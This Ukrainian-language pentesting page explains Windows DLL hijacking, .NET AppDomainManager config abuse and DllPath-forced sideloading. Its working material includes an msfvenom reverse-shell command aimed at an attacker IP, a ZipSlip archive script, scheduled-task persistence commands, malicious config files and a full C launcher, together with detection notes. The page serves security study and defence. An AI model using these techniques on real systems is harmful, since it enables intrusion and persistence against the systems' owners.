# <span class="translation-source-anchor" id="dll-hijacking"></span>Перехоплення DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

Перехоплення DLL полягає в тому, щоб змусити довірену програму завантажити шкідливу DLL. Цей термін охоплює кілька тактик, зокрема **підміну, ін’єкцію та побічне завантаження DLL**. Цей метод використовують переважно для виконання коду й закріплення в системі, а рідше — для підвищення привілеїв. Хоча тут основну увагу приділено підвищенню привілеїв, спосіб перехоплення залишається однаковим для різних цілей.

### <span class="translation-source-anchor" id="common-techniques"></span>Поширені методи

Для перехоплення DLL застосовують кілька методів, ефективність кожного з яких залежить від способу завантаження DLL програмою:<sup>[[4]](#references)</sup>

1. **Заміна DLL**: заміна справжньої DLL шкідливою, за потреби — із проксіюванням DLL для збереження функціональності оригінальної DLL.
2. **Перехоплення порядку пошуку DLL**: розміщення шкідливої DLL у шляху пошуку, що має вищий пріоритет за шлях до легітимної DLL, із використанням шаблону пошуку програми.
3. **Перехоплення фантомної DLL**: створення шкідливої DLL, яку програма завантажить, вважаючи її потрібною DLL, якої насправді не існує.
4. **Перенаправлення DLL**: зміна параметрів пошуку, як-от `%PATH%`, або файлів `.exe.manifest` / `.exe.local`, щоб спрямувати програму до шкідливої DLL.
5. **Заміна DLL у WinSxS**: заміна легітимної DLL шкідливим аналогом у каталозі WinSxS — метод, який часто пов’язують із побічним завантаженням DLL.
6. **Перехоплення DLL через відносний шлях**: розміщення шкідливої DLL у контрольованому користувачем каталозі разом із копією програми; цей підхід нагадує методи проксі-виконання двійкових файлів.

Програма також може використовувати **власний завантажувач DLL**. Привілейований процес може перелічити вміст дочірнього каталогу, як-от `Libraries` або `Plugins`, і передати вибрану DLL допоміжній програмі незалежно від стандартного порядку пошуку DLL у Windows. Якщо інший обліковий запис може створювати файли саме в цьому каталозі, розглядайте це як зачіпку для перевірки: з’ясуйте ідентичність процесу, фактичні списки керування доступом до каталогу, правило вибору файлів і наявність доступного шляху завантаження. Можливість запису до каталогу поруч із виконуваним файлом сама по собі не доводить, що процес завантажує звідти DLL.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Додавання імпорту до PE-файлу після встановлення

За класичного побічного завантаження довірений PE-файл не змінюється, а перехоплюється визначення DLL за назвою. Натомість **додавання імпорту** змінює PE-файл, який уже завантажила довірена програма. Зловмисник додає дескриптор імпорту та пов’язані з ним записи таблиць пошуку/IAT для контрольованої ним DLL. Коли Windows рекурсивно розв’язує цю залежність, вона відображає додану DLL у пам’ять і запускає її код ініціалізації всередині інакше легітимного процесу. Це модифікація PE-файлу на диску, а не та сама операція, що й заміна покажчика на функцію в активній IAT перехоплювачем під час виконання.<sup>[[31]](#references)[[32]](#references)</sup>

Змінений PE-файл може бути проміжною DLL постачальника, а не виконуваним файлом, який запускає користувач або Планувальник завдань. Типовий ланцюжок дій:<sup>[[32]](#references)</sup>

1. Скопіюйте легітимний виконуваний файл і його залежності до каталогу, контрольованого зловмисником.
2. Змініть структури імпорту однієї залежності так, щоб вони посилалися на шкідливу DLL, зберігши очікувані експорти залежності та її нормальну поведінку.
3. Налаштуйте автоматичний запуск або заплановане завдання для запуску легітимного виконуваного файла. Завантажувач відображає змінену залежність у пам’ять, а потім — щойно імпортовану DLL. Перегляньте [Підвищення привілеїв за допомогою Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks), щоб дізнатися про перелік завдань.
4. Не виконуйте ресурсомісткі операції в `DllMain`; спостережений завантажувач створив робочий потік і продовжив поетапне дешифрування в ньому.

Це відрізняється від компрометації ланцюга постачання на боці постачальника: пакет постачальника залишається чистим, а модифікація імпорту відбувається після встановлення. Під час первинного аналізу перевірте кожен модуль у каталозі проміжних файлів, а не лише EXE-файл-хост: порівняйте списки імпорту залежностей і хеші з відомою справною інсталяцією, перевірте підписи та дослідіть двійкові файли постачальника, запущені з неочікуваних каталогів із правом запису, як-от `C:\ProgramData`. Заплановане завдання, що вказує на скопійовану програму звітування про збої або оновлення в такому каталозі, — особливо корисний напрямок для подальшого аналізу.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Перехоплення AppDomainManager (`<exe>.config` + збірка зловмисника)

Класичне підвантаження DLL — не єдиний спосіб змусити довірений процес **.NET Framework** завантажити код зловмисника. Якщо цільовий виконуваний файл є **керованою** програмою, CLR також звертається до **файлу конфігурації програми** , названого за іменем виконуваного файла (наприклад, `Setup.exe.config`). У цьому файлі можна визначити власний **AppDomainManager**. Якщо конфігурація вказує на контрольовану зловмисником збірку, розміщену поруч із EXE-файлом, CLR завантажує її **до виконання звичайного коду програми** , і вона запускається в довіреному процесі.<sup>[[24]](#references)</sup>

Згідно зі схемою конфігурації .NET Framework від Microsoft, для використання власного диспетчера мають бути присутні обидва елементи: `<appDomainManagerAssembly>` і `<appDomainManagerType>`.<sup>[[16]](#references)[[17]](#references)</sup>

Мінімальна конфігурація:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Мінімальний диспетчер:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Практичні примітки:
- Цей прийом стосується лише **.NET Framework** . Він спирається на обробку конфігурації CLR, а не на порядок пошуку DLL у Win32.
- Хост має бути саме **керованим EXE-файлом**. Для швидкої перевірки виконайте `sigcheck -m target.exe` або `corflags target.exe`, чи перевірте наявність **заголовка середовища виконання CLR** у метаданих PE.
- Ім’я файла конфігурації має точно збігатися з іменем виконуваного файла (`<binary>.config`); зазвичай він розташований **поруч із EXE-файлом**.
- Цей прийом корисний із **підписаними двійковими файлами Microsoft або постачальника** , оскільки довірений EXE-файл залишається незмінним, тоді як шкідлива керована збірка виконується в тому самому процесі.
- Якщо вже є каталог інсталятора чи оновлення з правом запису, перехоплення AppDomainManager можна використати як **перший етап**, а на наступних етапах — класичне підвантаження DLL або рефлексивне завантаження.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Підписаний тип AppDomainManager як елемент конфігураційного файла

У звичайному описаному вище сценарії перехоплення AppDomainManager у конфігурації вказується збірка зловмисника. Інший сценарій для .NET Framework використовує **підписану збірку**, розміщену поруч із хостом або доступну іншим шляхом; її тип диспетчера читає дані зі допоміжного файла, контрольованого зловмисником. Зловмиснику все одно потрібен контроль над файлом `.exe.config`, розташованим поруч із керованим хостом, і над вторинними файлами; підпис вибраної збірки не робить її конфігураційні дані безпечними. Механізм конфігурації є усталеною поведінкою AppDomainManager, тоді як описаний нижче ланцюжок із підписаним типом спостерігався під час аналізу NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

У цьому ланцюжку конфігурація вибирає `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` з `Microsoft.HostIntegration.Connectors`. Під час ініціалізації вона шукає `fabric.config` у каталозі програми. Запис `customType` вказує `System.Resources.ResXResourceSet` і передає `Resources.resx` як аргумент конструктора, звертаючись до аналізатора ресурсів без постачання створеної зловмисником DLL менеджера. Для цього потрібні пов’язана з AppFabric підписана збірка та іменовані класи платформи, які мають бути доступні на цільовій системі; це не універсальна властивість будь-якого керованого EXE.<sup>[[35]](#references)</sup> Налаштований AppDomainManager також вимагає застосунку з повною довірою; інакше CLR видає `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Вміст `Resources.resx` є точкою десеріалізації, а не просто файлом даних; див. [RESX до BinaryFormatter і XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). На описаному етапі завантажувач XAML також отримував ключ AES із хешу SHA-256 від **повного командного рядка хоста, переведеного в нижній регістр** і використовував перші 16 байтів декодованого блоба як вектор ініціалізації (IV). Тому повторне відтворення файлів із іншим командним рядком завершується помилкою розшифрування ще до завантаження наступного XAML.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager як завантажувач і початковий етап для запланованого завдання

Практична схема вторгнення полягає в поєднанні довіреного керованого EXE зі шкідливими `*.config` і DLL AppDomainManager, яка виконує роль лише **невеликого початкового завантажувача**:<sup>[[25]](#references)</sup>

1. Користувач запускає підписаний інсталятор або засіб оновлення .NET із правдоподібного розташування, наприклад `%USERPROFILE%\Downloads`.
2. Сусідній файл конфігурації змушує CLR завантажити збірку зловмисника **до** початку роботи логіки легітимної програми.
3. Шкідливий менеджер виконує **перевірку шляху** (наприклад, продовжує роботу, лише якщо хостовий EXE запущено з `Downloads`, і дозволяє другому етапу запускатися лише з `%LOCALAPPDATA%`).
4. Якщо перевірку пройдено, він завантажує справжнє корисне навантаження в доступний для запису користувачем шлях, наприклад `%LOCALAPPDATA%\PerfWatson2.exe`, і налаштовує закріплення в системі за допомогою запланованого завдання.

Чому цей варіант важливий:
- Підписаний хостовий EXE залишається незмінним, тож аналіз підозрілих дій, що перевіряє лише хеш основного бінарного файла, може не виявити компрометацію.
- Простий **захист від аналізу на основі шляху** є поширеним: перенесення трійки ZIP/EXE/DLL на робочий стіл, у Temp або до шляху пісочниці може навмисно розірвати ланцюжок.
- DLL AppDomainManager першого етапу може бути крихітною та малопомітною, поки справжній імплант завантажується пізніше.

Мінімальний приклад закріплення в системі, який часто трапляється з цією схемою:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` означає **найвищий доступний рівень** для цього користувача/сеансу; сам по собі цей параметр не гарантує підвищення привілеїв до SYSTEM.
- Цю техніку частіше класифікують як **виконання/закріплення в системі через зловживання конфігурацією .NET** , а не як класичне перехоплення порядку пошуку відсутньої DLL, хоча оператори часто поєднують обидва методи.

Орієнтири для виявлення:
- Підписані виконувані файли .NET, запущені зі **шляхів розпакування ZIP**, `Downloads`, `%TEMP%` або інших папок, доступних для запису користувачеві, із **розташованим поруч** `<exe>.config`.
- Нові заплановані завдання, дія яких указує на `%LOCALAPPDATA%`, `%APPDATA%` або `Downloads`, а їхні назви імітують засоби оновлення браузера чи постачальника.
- Короткочасні керовані процеси початкового завантаження, які одразу завантажують інший EXE, а потім запускають `schtasks.exe`.
- Зразки, які завершують роботу на ранньому етапі, якщо шлях до виконуваного файла не відповідає очікуваному каталогу профілю користувача.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Перехоплення наявного запланованого завдання для повторного запуску ланцюжка sideloading

Для забезпечення постійної присутності не шукайте лише **створення нового завдання**. Деякі групи зловмисників чекають, поки легітимний інсталятор створить **звичайне завдання засобу оновлення** , а потім **переписують дію завдання** , щоб наявні назва, автор і тригер залишалися звичними для фахівців із захисту.

Типовий робочий процес:
1. Установіть/запустіть легітимне програмне забезпечення та визначте завдання, яке воно зазвичай створює.
2. Експортуйте XML завдання та занотуйте поточні значення `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Замініть лише дію, щоб завдання запускало ваш **довірений EXE-файл-хост** із проміжного каталогу, доступного для запису користувачам; цей файл далі завантажить DLL або завантажить справжнє корисне навантаження через AppDomain.
4. Повторно зареєструйте завдання з тією самою назвою, замість того щоб створювати новий очевидний артефакт постійної присутності.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Чому це менш помітно:
- Назва завдання й надалі може виглядати легітимною (наприклад, як назва засобу оновлення постачальника).
- Його запускає **служба планувальника завдань** , тому під час перевірки батьківського процесу та його предків часто виявляється очікуваний ланцюжок планувальника, а не `explorer.exe`.
- Команди DFIR, які шукають лише **нові назви завдань** , можуть пропустити завдання, реєстрація якого вже існувала, але дія якого тепер указує на `%LOCALAPPDATA%`, `%APPDATA%` або інший шлях, контрольований зловмисником.

Швидкі напрямки пошуку:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Порівняйте XML-файли `C:\Windows\System32\Tasks\*` і метадані `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` з базовим зразком.
- Створюйте сповіщення, коли **завдання засобу оновлення з назвою постачальника** запускається з **каталогів, доступних для запису користувачам** або запускає EXE-файл .NET із розміщеним поруч файлом `*.config`.

> [!TIP]
> Щоб ознайомитися з покроковим ланцюжком, у якому до sideloading DLL додаються HTML-проміжне розміщення, конфігурації AES-CTR і імпланти .NET, перегляньте наведений нижче робочий процес.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Прив’язування етапу, завантаженого через sideloading, до командного рядка служби

Для DLL, завантаженої через sideloading, може знадобитися не лише очікуваний EXE-файл-хост і назва DLL. Mandiant описала завантажувач, який прив’язує розшифрування корисного навантаження до аргументу командного рядка та назви виконуваного файла-хоста.<sup>[[33]](#references)</sup> У пізнішому ланцюжку, що спирався на службу, скопійований легітимний файл-хост завантажив сусідній `mscoree.dll`, який експортував `LockClrVersion` і розшифровував вбудований етап, лише попередньо отримавши ключ AES-128 з аргументу служби та базової назви виконуваного файла-хоста. Кожен вхідний параметр обрізали або доповнювали нульовими байтами до 16 байтів; побайтовий ключ обчислювався так: `argument XOR embedded_key XOR executable_basename`, після чого корисне навантаження розшифровували за допомогою AES-CBC без доповнення. Перейменування файла-хоста або його запуск без очікуваного аргументу змінює ключ і перешкоджає розшифруванню цього етапу, навіть якщо DLL усе ще завантажується. Зберігайте точний аргумент командного рядка та базове ім’я під час відтворення або аналізу цього варіанта.<sup>[[34]](#references)</sup>

Це **фільтр корисного навантаження, накладений на звичайне завантаження DLL збоку**, а не нове правило порядку пошуку DLL і не самостійний механізм підвищення привілеїв. Рівень привілеїв у результаті визначається контекстом безпеки служби. У [робочому процесі C2 через GitHub issue/file](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) окремо описано пізніший транспорт.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Пошук відсутніх DLL

Найпоширеніший спосіб знайти відсутні DLL у системі — запустити [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) із набору Sysinternals, **встановивши** **два наведені нижче фільтри**:

![Поширені методи — пошук відсутніх DLL: найпоширеніший спосіб знайти відсутні DLL у системі — запустити procmon із набору Sysinternals і встановити два наведені нижче фільтри](<../../../images/image (961).png>)

![Поширені методи — пошук відсутніх DLL: найпоширеніший спосіб знайти відсутні DLL у системі — запустити procmon із набору Sysinternals і встановити два наведені нижче фільтри](<../../../images/image (230).png>)

і показувати лише **активність файлової системи**:

![Поширені методи — пошук відсутніх DLL: і показувати лише активність файлової системи](<../../../images/image (153).png>)

Якщо ви шукаєте **відсутні DLL загалом** , **залиште** це запущеним на кілька **секунд**.\
Якщо ви шукаєте **відсутню DLL у певному виконуваному файлі**, додайте інший фільтр, наприклад **«Process Name» «contains» `<exec name>`**, запустіть його й припиніть захоплення подій.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Експлуатація відсутніх DLL

Щоб підвищити привілеї, знайдіть **DLL, яку привілейований процес намагається завантажити** з розташування, доступного вам для запису. Таке може статися, якщо ви контролюєте каталог, який перевіряється раніше за каталог із легітимною DLL, або якщо потрібна DLL відсутня, а ви можете записати файл в один із каталогів пошуку.

### <span class="translation-source-anchor" id="dll-search-order"></span>Порядок пошуку DLL

**У** [**документації Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **описано, як саме завантажуються DLL.**

**Програми Windows** шукають DLL за набором **заздалегідь визначених шляхів пошуку**, дотримуючись певної послідовності. Проблема перехоплення DLL виникає, коли шкідливу DLL навмисно розміщують в одному з цих каталогів, щоб її було завантажено раніше за справжню DLL. Щоб запобігти цьому, програма має використовувати абсолютні шляхи під час звернення до потрібних їй DLL.

Нижче наведено **порядок пошуку DLL у 32-розрядних** системах:

1. Каталог, з якого завантажено програму.
2. Системний каталог. Скористайтеся функцією [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya), щоб отримати шлях до цього каталогу.(_C:\Windows\System32_)
3. 16-розрядний системний каталог. Функції для отримання шляху до цього каталогу немає, але він бере участь у пошуку. (_C:\Windows\System_)
4. Каталог Windows. Скористайтеся функцією [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya), щоб отримати шлях до цього каталогу.
   1. (_C:\Windows_)
5. Поточний каталог.
6. Каталоги, перелічені в змінній середовища PATH. Зауважте, що сюди не входить шлях для окремої програми, указаний у розділі реєстру **App Paths** . Розділ **App Paths** не використовується під час обчислення шляху пошуку DLL.

Це **стандартний** порядок пошуку, коли ввімкнено **SafeDllSearchMode** . Якщо цей режим вимкнено, поточний каталог переміщується на друге місце. Щоб вимкнути цю функцію, створіть значення реєстру **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** і задайте йому значення 0 (типово режим увімкнено).

Якщо функцію [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) викликано з параметром **LOAD_WITH_ALTERED_SEARCH_PATH** , пошук починається в каталозі виконуваного модуля, який завантажує **LoadLibraryEx** .

Нарешті, DLL можна завантажити за абсолютним шляхом, а не за назвою. У такому разі Windows шукає саму DLL лише за цим шляхом; залежності, запитані за назвою, і далі шукаються у відповідному порядку.

Є й інші способи змінити порядок пошуку, але я не пояснюватиму їх тут.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Поєднання довільного запису файлу з перехопленням завантаження відсутньої DLL

**Пов’язана техніка:** [перемикання точки монтування під контролем oplock під час привілейованого усунення проблем](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Використовуйте фільтри **ProcMon** (`Process Name` = цільовий EXE, `Path` закінчується на `.dll`, `Result` = `NAME NOT FOUND`), щоб зібрати назви DLL, які шукає процес, але не може знайти.<sup>[[14]](#references)</sup>
2. Якщо двійковий файл запускається за **розкладом/як служба**, DLL з однією з цих назв, розміщена в **каталозі програми** (пункт № 1 у порядку пошуку), завантажиться під час наступного запуску. В одному випадку зі сканером .NET процес шукав `hostfxr.dll` у `C:\samples\app\`, перш ніж завантажити справжню копію з `C:\Program Files\dotnet\fxr\...`.
3. Створіть DLL із корисним навантаженням (наприклад, зворотною оболонкою) і будь-яким експортом: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Якщо ваш примітив — це **довільний запис файлів у стилі ZipSlip**, створіть ZIP-архів, запис якого виходить за межі каталогу розпакування, щоб DLL потрапила до каталогу програми:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Доставте архів до відстежуваної вхідної папки чи спільного ресурсу; коли заплановане завдання перезапустить процес, він завантажить шкідливу DLL і виконає ваш код від імені облікового запису служби.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Розміщення в каталозі підвантаження DLL через конфігурацію

Віддалено отримана **конфігурація ресурсів**, а не лише маніфест оновлення виконуваного файла, може визначати, куди клієнт зберігає завантажені файли. У вразливих випусках Windows-версії методу введення Sogou до версії 16.10 команда `SGTool.exe --appid=scdreg -update` отримувала через HTTP конфігурацію піктограм брендованих словників. У відповіді використовувався AES-256-CBC із ключем і вектором ініціалізації, вбудованими в `SGTool.exe`, тож шифрування не автентифікувало сервер. Зловмисник, який контролював розпізнавання DNS або HTTP-відповідь, міг надіслати підмінену зашифровану конфігурацію. Можна було змінити URL-адреси завантаження, відповідні значення `md5` і поля призначення `icon` в один спосіб; контрольна сума перевіряла вибрані зловмисником файли, а не їхнє походження від постачальника.<sup>[[36]](#references)</sup>

Відстежте ланцюжок **поле конфігурації → збережений файл → тригер виконання**. У цьому випадку підроблені записи піктограм зберігали підписаний виконуваний файл як `\SogouInput\Components\SogouComMgr.exe`, а DLL — як `\SogouInput\Components\libcef.dll`. Пізніше встановлення або завантаження компонента запустило підмінений менеджер, який завантажив сусідню DLL. Або ж легітимний менеджер міг запустити підготовлений допоміжний виконуваний файл із каталогу `\Components\biz_center\<version_number>\`, названого відповідно до версії, під час обробки `-invoke BizCenterComBundle BizCenterCom`; тоді допоміжний файл завантажив DLL із сусіднього каталогу. Ці способи не можна використовувати одночасно: перший підміняє менеджер, потрібний для другого. Обидва способи можуть порушити роботу застосунку, а нова версія компонента може обійти підготовлений каталог із назвою відповідно до версії. Виконання відбувається в контексті компонента, а не обов’язково з підвищеними привілеями. Про пов’язану межу неавтентифікованого доступу до метаданих/контрольних сум див. [перехоплення роботи автоматичного оновлювача](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Примусове використання sideloading через RTL_USER_PROCESS_PARAMETERS.DllPath

Просунутий спосіб детерміновано впливати на шлях пошуку DLL для щойно створеного процесу — задати поле DllPath у RTL_USER_PROCESS_PARAMETERS під час створення процесу за допомогою нативних API ntdll. Якщо вказати тут контрольований зловмисником каталог, можна змусити цільовий процес, який шукає імпортовану DLL за назвою (без абсолютного шляху й без безпечних прапорців завантаження), завантажити шкідливу DLL із цього каталогу.

Ключова ідея
- Створіть параметри процесу за допомогою RtlCreateProcessParametersEx і задайте власний DllPath, що вказує на контрольовану вами папку (наприклад, каталог, де міститься ваш дропер/розпаковувач).
- Створіть процес за допомогою RtlCreateUserProcess. Коли цільовий виконуваний файл шукає DLL за назвою, завантажувач під час пошуку перевіряє вказаний DllPath, що дає змогу надійно виконати sideloading, навіть якщо шкідлива DLL розташована не поруч із цільовим EXE.

Notes/limitations
- Це впливає на дочірній процес, що створюється; на відміну від цього, SetDllDirectory впливає лише на поточний процес.
- Цільовий процес має імпортувати DLL або завантажувати її за назвою через LoadLibrary (без абсолютного шляху й без використання LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Перехопити KnownDLLs і жорстко задані абсолютні шляхи неможливо. Експортовані функції-переадресатори й SxS можуть змінити пріоритетність.

Мінімальний приклад на C (ntdll, широкі рядки, спрощена обробка помилок):

<details>
<summary>Повний приклад на C: примусове sideloading DLL через RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Приклад практичного використання
- Розмістіть шкідливий xmllite.dll (який експортує потрібні функції або перенаправляє виклики до справжньої DLL) у каталозі DllPath.
- Запустіть підписаний виконуваний файл, який, як відомо, шукає xmllite.dll за назвою, скориставшись описаною вище технікою. Завантажувач знаходить імпорт у вказаному DllPath і виконує sideloading вашої DLL.

Відомо про використання цієї техніки в реальних атаках для створення багатоступеневих ланцюжків sideloading: початковий завантажувач розміщує допоміжну DLL, яка потім запускає підписаний Microsoft і придатний до перехоплення виконуваний файл із власним DllPath, щоб примусово завантажити DLL зловмисника з проміжного каталогу.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Перехоплення AppDomainManager у .NET через `.exe.config`

Для цілей на **.NET Framework** sideloading можна виконати **до `Main()`** без патчення пам’яті, зловживаючи сусіднім файлом **`.exe.config`** застосунку. Замість того щоб покладатися лише на порядок пошуку DLL у Win32, зловмисник розміщує легітимний EXE-файл .NET поруч зі шкідливим конфігураційним файлом і однією чи кількома контрольованими зловмисником збірками.

Як працює ланцюжок:<sup>[[15]](#references)[[22]](#references)</sup>
1. Запускається EXE-файл хоста, і **CLR зчитує `<exe>.config`**.
2. Конфігурація задає **`<appDomainManagerAssembly>`** і **`<appDomainManagerType>`** , щоб середовище виконання створило контрольований зловмисником `AppDomainManager`.
3. Зловмисний менеджер отримує можливість виконання **до `Main()`** у процесі довіреного хоста.
4. Та сама конфігурація може змусити CLR спочатку шукати локальні збірки (наприклад, `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`), а також послабити перевірку й телеметрію середовища виконання без виправлень у пам’яті.

Типова схема кампанії (точна вкладеність може відрізнятися залежно від директиви / версії CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Чим це корисно:
- **`<probing privatePath="."/>`** забезпечує пошук збірок у каталозі програми, перетворюючи цю папку на передбачувану поверхню для сайдлоадингу.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** передають виконання зловмисному коду під час ініціалізації CLR, ще до запуску логіки легітимної програми.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** дає змогу програмі з повною довірою завантажувати непідписані або підроблені збірки без помилки перевірки сильного імені.<sup>[[19]](#references)</sup>
